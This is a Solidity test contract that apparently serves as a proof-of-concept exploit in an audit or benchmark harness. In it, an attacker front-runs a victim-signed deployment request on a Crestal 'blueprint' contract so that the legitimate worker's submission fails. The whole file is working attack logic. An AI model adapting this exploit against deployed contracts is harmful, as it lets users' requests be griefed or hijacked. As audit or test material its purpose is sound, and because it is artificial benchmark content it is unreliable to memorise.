// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_108_L04_r1 is ExhibitHarness {
    uint256 private constant VICTIM_PK = 0xB0B;
    address private victim;
    address private attacker;
    address private worker;
    string private constant BASE64 = "base64Proposal";
    string private constant SERVER = "app.crestal.network";

    function exploit() internal override {
        victim = vm.addr(VICTIM_PK);
        attacker = address(0xBAD);
        worker = address(0x1234);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _impact("cond_victim_signature", 1);
        _impact("cond_admin_action", 1);

        _setupPayment();

        bytes32 projA = keccak256("projA");
        bytes32 reqA = _createSignedRequest(projA);
        vm.prank(worker);
        bool okBefore = _probe(
            "submitDeploymentRequest",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", projA, reqA)
        );
        assertTrue(okBefore, "before probe failed");

        bytes32 projB = keccak256("projB");
        bytes32 reqB = _createSignedRequest(projB);
        vm.prank(attacker);
        blueprint.submitDeploymentRequest(projB, reqB);

        vm.prank(worker);
        bool okAfter = _probe(
            "submitDeploymentRequest",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", projB, reqB)
        );
        assertFalse(okAfter, "after probe succeeded");
    }

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _createSignedRequest(bytes32 projectId) private returns (bytes32 requestID) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId, BASE64, SERVER);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(VICTIM_PK, digest);
        bytes memory sig = abi.encodePacked(r, s, v);
        requestID = blueprint.createAgentWithTokenWithSig(
            projectId, BASE64, address(0), SERVER, address(mockToken), sig
        );
    }
}
